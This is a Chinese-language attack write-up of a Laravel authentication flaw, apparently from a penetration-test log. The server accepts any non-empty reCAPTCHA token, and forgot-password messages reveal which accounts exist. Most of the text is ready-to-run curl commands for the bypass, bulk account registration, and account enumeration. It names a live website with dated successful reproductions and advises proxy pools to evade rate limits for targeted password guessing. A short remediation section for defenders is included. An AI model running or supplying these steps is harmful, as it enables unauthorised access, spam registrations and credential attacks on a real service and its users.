# Laravel 认证表单 reCAPTCHA「仅 required」绕过 + forgot-password 用户枚举

## 一句话
`g-recaptcha-response` 被当成普通必填字段，服务端从不向 Google 发 siteverify；提交任意非空串即可越过验证码进入口令/注册逻辑。配合 forgot-password 的 flash 差异可先枚举账号再定向爆破。

## 适用面与前置
- 目标为 Laravel 会话认证站点（表单含 `name="_token"`，失败回显是 Laravel validation 句式，cookie 有 `XSRF-TOKEN` / `*_session`）。
- 页面嵌了 Google reCAPTCHA v2/v3，但**只有前端组件**，后端没接 siteverify。
- 无需任何凭据；先 GET 登录页拿本会话 `_token` + Cookie。
- 实测环境：LiteSpeed + Laravel，入口 `/account/login`、`/account/register`、`/account/forgot-password`。

## 判定流程（三发对照，核心）
先建会话，再依次发同一表单：

```bash
T=https://TARGET
J=$(mktemp)          # cookie jar

# 0) 取 token 与 session（若前面有 JS 挑战/WAF，需重试或带上正确 UA）
curl -sk -c $J "$T/account/login" -o login.html
TOKEN=$(grep -oP 'name="_token"\s+value="\K[^"]+' login.html | head -1)
echo "token=$TOKEN"

# A) 不提供 g-recaptcha-response —— 证明它是"必填字段"
curl -sk -b $J -c $J -o /dev/null -w "A:%{http_code} %{redirect_url}\n" \
  -X POST "$T/account/login" \
  -d "_token=$TOKEN&email=x@example.com&password=WrongPass123"
curl -sk -b $J "$T/account/login" | grep -i "g-recaptcha-response"
# 期望：The g-recaptcha-response field is required.

# B) 给任意非空垃圾 token + 错密码 —— 证明"已越过验证码"
curl -sk -b $J -c $J -o /dev/null -w "B:%{http_code} %{redirect_url}\n" \
  -X POST "$T/account/login" \
  -d "_token=$TOKEN&email=x@example.com&password=WrongPass123&g-recaptcha-response=junkTOKEN123"
curl -sk -b $J "$T/account/login" | grep -i "credentials"
# 期望：These credentials do not match our records.
```

判据：
- A 出现 `...field is required.` → 后端确实把 token 当字段校验（不是完全没有）。
- B 出现「凭据不匹配」/「密码错误」之类 → **验证码已被放行**，请求进入了口令比对分支。
- 若 B 仍报验证码错误/必填 → 服务端接了 siteverify 或校验了签名，本条不成立。

## 注册链路同缺陷（可批量注册）

```bash
curl -sk -b $J -c $J -D- -o /dev/null -X POST "$T/account/register" \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode "first_name=John" --data-urlencode "last_name=Smith" \
  --data-urlencode "email=probe_$(date +%s)@example.com" \
  --data-urlencode "phone=12345678" \
  --data-urlencode "country=Hong Kong:+852" \
  --data-urlencode "invite=" \
  --data-urlencode "password=<REDACTED>" --data-urlencode "password_confirmation=<REDACTED>" \
  --data-urlencode "i_agree=yes" \
  --data-urlencode "g-recaptcha-response=junkTOKEN123"
# 判据：HTTP/1.1 302 + Location: https://TARGET/account/user/dashboard  → 注册成功、验证码未被校验
```

注册字段（first_name/last_name/phone/country/invite/i_agree）按目标表单实际字段调整，缺字段会回 302 到登录页并在 flash 里报具体 required 的字段名——直接用报错反推字段全集。

## 用新建账号真实登录（验证绕过不止于报错差异）

```bash
curl -sk -b $J -c $J -D- -o /dev/null -X POST "$T/account/login" \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode "email=probe_xxx@example.com" \
  --data-urlencode "password=<REDACTED>" \
  --data-urlencode "g-recaptcha-response=junkTOKEN123"
# 判据：302 → /account/user/dashboard，且 Cookie 中出现认证 session
```

登录后常见的下一道门槛（实测）：`verified` 中间件会把 `/account/user/dashboard`、`/account/user/settings`
302 到 `/account/verify-email`（需邮箱验证），`/account/user/profile`、`/account/kyc`、`/account/deposit` 直接 404。
即：**能拿到的只是未验证的普通用户会话，不构成后台/资金面权限**。有邮箱验证环节时还需另找邮箱可控或验证码缺陷。

## forgot-password 账号枚举 oracle

```bash
for e in admin@TARGETDOMAIN support@TARGETDOMAIN nouser_zz9@TARGETDOMAIN; do
  curl -sk -b $J -c $J -o /dev/null -X POST "$T/account/forgot-password" \
    --data-urlencode "_token=$TOKEN" --data-urlencode "email=$e"
  echo "== $e"
  curl -sk -b $J "$T/account/forgot-password" | grep -iE "emailed your password reset|reset link"
done
```

判据：
- 存在 → flash `We have emailed your password reset link!`
- 不存在 → 无该文案（页面仅回普通提示）

两个已知有效账号（admin@ / support@ 域名邮箱）与随机邮箱构成阴性对照，稳定可复现。
注意：`POST` 本身都是 302，差异只在**跟随后的 flash**，所以必须带同一 cookie jar 再 GET 一次。

## 限流与爆破可行性（实测）
- 登录：`x-ratelimit-limit: 10` / 分钟，按**真实来源 IP** 计。
- 会话内伪造 `X-Forwarded-For` 无效（`x-ratelimit-remaining` 继续递减），耗尽后 429。
- 结论：验证码绕过只解决了"打码成本"，不解决频率；在线口令审计必须配代理池，并读 `x-ratelimit-remaining` 自适应节流。
- 枚举出的账号 + 绕过后的无码校验 = 定向弱口令尝试的最短路径（每 IP 每分钟 10 次）。

## 修复判据（给防守方）
1. 服务端必须调用 `https://www.google.com/recaptcha/api/siteverify` 校验 success/action/hostname/score，不能只靠 `required` 规则。
2. forgot-password 统一响应文案 + 统一响应时间。
3. 登录/注册按 IP + 账号双维度限流，并统计验证码失败次数。

## 常见失败原因
- **B 仍回「验证码错误」** → 真的接了 siteverify；换个思路（OCR/打码/协议复现），本条不适用。
- **所有 POST 都 302 到同一页且无 flash** → 页面用了无状态前端校验或返回 JSON（AJAX 登录），需改看 `XHR` 响应而不是跟随后 GET。
- **`_token` 取不到** → 有 openresty/WAF 的 JS 挑战（"One moment, please"），需重试几次或补 UA/Referer。
- **429 很早出现** → 说明限流按 IP 且可能更严；先停手降低频率，别把它误判成"账号被锁"。

## 复现记录
- 2026-11-03 13:1x / 14:20–14:24 UTC 两轮在现场（https://gcrig.com）用 curl 手工会话复现：
  A → `The g-recaptcha-response field is required.`；B → `These credentials do not match our records.`；
  注册 junkTOKEN123 → 302 `/account/user/dashboard`；随后用新账号登录同样 302 到 dashboard；
  forgot-password：admin@ / support@ 回显 reset link 文案，contact@ / 随机邮箱无此文案。
- finding#135 经 finding_checks 判定 verified / status=confirmed。
- 未验证点：未能排除 Google 在其它条件（如 v3 score 缺失）下回退放行，但两次独立对照已稳定成立。
